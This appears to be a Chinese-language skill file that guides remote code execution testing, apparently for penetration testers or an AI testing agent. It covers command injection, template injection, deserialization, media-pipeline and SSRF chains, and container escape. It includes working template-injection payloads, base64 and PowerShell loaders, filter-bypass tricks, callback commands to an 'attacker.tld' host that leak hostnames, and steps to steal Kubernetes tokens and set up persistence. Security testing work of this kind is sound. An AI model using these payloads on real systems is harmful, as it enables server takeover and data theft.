---
name: rce
description: 覆盖命令注入、反序列化、模板注入和代码执行的RCE测试
---

# RCE（远程代码执行）

当用户输入能够触及代码执行基元（如操作系统命令封装器、动态求值器、模板引擎、反序列化器、媒体处理管道以及构建/运行时工具链）时，远程代码执行会导致服务器被完全控制。重点在于使用隐蔽、可移植的探测方法，仅在必要时才链式调用以获得稳定交互式控制。

## 攻击面

**命令执行**
- 通过封装器（Shell、系统工具、CLI）执行操作系统命令

**动态求值**
- 模板引擎、表达式语言、eval/vm

**反序列化**
- 不安全的反序列化及跨语言的 Gadget 链

**媒体处理管道**
- ImageMagick、Ghostscript、ExifTool、LaTeX、ffmpeg

**SSRF 链式攻击**
- 内部服务暴露的执行基元（FastCGI、Redis）

**容器逃逸**
- 应用RCE升级为节点/集群沦陷（通过Docker/Kubernetes）

## 检测通道

### 基于时间的检测

**Unix**
- `;sleep 1`，`` `sleep 1` ``，`|| sleep 1`
- 使用短子命令的门控延迟以减少噪音

**Windows**
- CMD：`& timeout /t 2 &`，`ping -n 2 127.0.0.1`
- PowerShell：`Start-Sleep -s 2`

### OAST（带外交互检测）

**DNS**
```bash
nslookup $(whoami).x.attacker.tld
```

**HTTP**
```bash
curl https://attacker.tld/$(hostname)
```

### 基于输出的检测

**直接输出**
```bash
;id;uname -a;whoami
```

**编码输出**
```bash
;(id;hostname)|base64
```

## 关键漏洞类型

### 命令注入

**分隔符与操作符**
- Unix：`; | || & && `cmd` $(cmd) $() ${IFS}` 换行符/制表符
- Windows：`& | || ^`

**参数注入**
- 向CLI参数注入标志位/文件名（例如 `--output=/tmp/x`，`--config=`）
- 通过交替使用引号和转义符跳出引号包裹的片段
- 环境变量展开：`$PATH`、`${HOME}`、命令替换
- Windows：`%TEMP%`、`!VAR!`、PowerShell `$(...)`

**路径与内置命令混淆**
- 使用绝对路径（`/usr/bin/id`）而非依赖PATH
- 当 `id` 被过滤时，使用内置命令或替代工具（`printf`、`getent`）
- 使用 `sh -c` 或 `cmd /c` 封装器以调用Shell

**绕过技巧**
- 空白字符/IFS：`${IFS}`、`$'\t'`、`<`
- 令牌拆分：`w'h'o'a'm'i`、`w"h"o"a"m"i`
- 变量拼接：`a=i;b=d; $a$b`
- Base64加载器：`echo payload | base64 -d | sh`
- PowerShell：`IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...)))`

### 模板注入

识别服务端模板引擎：Jinja2/Twig/Blade/Freemarker/Velocity/Thymeleaf/EJS/Handlebars/Pug

**最小探测载荷**
```
Jinja2: {{7*7}} → {{cycler.__init__.__globals__['os'].popen('id').read()}}
Twig: {{7*7}} → {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}
Freemarker: ${7*7} → <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
EJS: <%= global.process.mainModule.require('child_process').execSync('id') %>
```

### 反序列化与表达式语言

**Java**
- 通过 CommonsCollections/BeanUtils/Spring 构建 Gadget 链
- 工具：ysoserial
- 当可触发JNDI/LDAP查询时的JNDI/LDAP链（Log4Shell式攻击）

**.NET**
- BinaryFormatter/DataContractSerializer
- 接受不受信任的ViewState且无MAC校验的API

**PHP**
- `unserialize()` 和 PHAR 元数据
- 框架和插件中的自动加载 Gadget 链

**Python/Ruby**
- pickle、`yaml.load`/`unsafe_load`、Marshal
- 消息队列/缓存中的自动反序列化

**表达式语言**
- OGNL/SpEL/MVEL/EL 能够访问 Runtime/ProcessBuilder/exec

### 媒体与文档处理管道

**ImageMagick/GraphicsMagick**
- policy.xml 可能限制委托程序；仍需测试传统攻击向量
```
push graphic-context
fill 'url(https://x.tld/a"|id>/tmp/o")'
pop graphic-context
```

**Ghostscript**
- PDF/PS 中的 PostScript：`%pipe%id` 文件操作符

**ExifTool**
- 构造的元数据调用外部工具或触发库漏洞

**LaTeX**
- `\write18`/`--shell-escape`、`\input` 管道；pandoc 过滤器

**ffmpeg**
- 由编译时标志决定的 concat/protocol 技巧

### SSRF 到 RCE

**FastCGI**
- `gopher://` 到 php-fpm（构造FPM记录以调用 system/exec）

**Redis**
- `gopher://` 写入 crontab/authorized_keys 或 webroot
- 允许情况下的模块加载

**管理接口**
- Jenkins 脚本控制台、Spark UI、内部可达的 Jupyter 内核

### 容器与 Kubernetes

**Docker**
- 从应用RCE出发，检查 `/.dockerenv`、`/proc/1/cgroup`
- 枚举挂载点和能力：`capsh --print`
- 可利用点：已挂载的 docker.sock、hostPath 挂载、特权容器
- 写入 `/proc/sys/kernel/core_pattern` 或使用 `--privileged` 挂载宿主机

**Kubernetes**
- 从 `/var/run/secrets/kubernetes.io/serviceaccount` 窃取服务账号令牌
- 查询 API 获取 Pods/Secrets；枚举 RBAC
- 与 kubelet（10250/10255 端口）通信；在 Pod 中执行命令
- 通过特权 Pod、hostPath 挂载或 DaemonSet 实现权限提升

## 绕过技术

**编码差异**
- URL 编码、Unicode 归一化、注释插入、大小写混合
- 请求走私以访问不同的解析器

**二进制替代**
- 绝对路径和替代二进制文件（busybox、sh、env）
- Windows 变体（PowerShell 与 CMD）
- 受限语言环境绕过

## 后渗透利用

**权限提升**
- `sudo -l`；SUID 二进制文件；能力查看（`getcap -r / 2>/dev/null`）

**持久化**
- crontab/systemd/用户服务；需认证的 Web Shell
- 插件钩子；CI/CD 供应链

**横向移动**
- SSH 密钥、云元数据凭据、内部服务令牌

## 测试方法论

1. **识别注入点** - 命令封装器、模板渲染、反序列化、文件转换器、报告生成器、插件钩子
2. **建立检测方式** - 时序、DNS/HTTP 回调、或确定性输出差异（长度/ETag）
3. **确认上下文** - 用户、工作目录、PATH、Shell、SELinux/AppArmor、容器化状态
4. **映射边界** - 读写位置、出站出口
5. **逐步实现控制** - 文件写入、计划执行、服务重启钩子

## 验证

1. 提供一个最小、可靠的探测方式（DNS/HTTP/时序），证明代码执行能力
2. 展示命令上下文（uid、gid、cwd、env）及受控输出
3. 在应用约束条件下展示持久化或文件写入能力
4. 如果处于容器环境中，证明边界穿越尝试（宿主机文件、Kube API）及其成功与否
5. 保持 PoC 最小化，并能跨传输方式和运行环境可重现

## 误报判定

- 仅产生崩溃或超时而无受控行为
- 过滤后仅能执行有限命令子集，且无攻击者可控参数
- 沙箱化解释器在受限VM中运行，无IO或进程创建能力
- 模拟输出并非来自实际执行的命令

## 影响

- 以应用用户身份实现的远程系统控制；可能提权至 root
- 数据窃取、加密/签名密钥泄露、供应链植入、横向移动
- 结合容器/Kubernetes 配置不当可导致集群沦陷

## 专家技巧

1. 优先使用 OAST 探测方式；避免长时间休眠——短门控延迟可减少噪音
2. 当命令注入受限时，转向文件写入或反序列化/SSTI路径
3. 将转换器/渲染器视作一类注入点；它们通常以独立进程运行并拥有强大的委托能力
4. 对于 Java/.NET，枚举类路径/程序集和已知 Gadget；通过带外载荷验证
5. 确认环境：PATH、Shell、umask、SELinux/AppArmor、容器能力
6. 保持载荷的可移植性（POSIX/BusyBox/PowerShell），尽量减少外部依赖
7. 记录能够证明持久性影响的最小结利用链；避免不必要的 Shell 交互

## 总结

RCE 是执行边界的属性。找到注入点，建立隐蔽的探测方式，仅在必要时才升级到持久控制。跨传输方式和运行环境进行验证；不同代码路径的防御措施往往各不相同。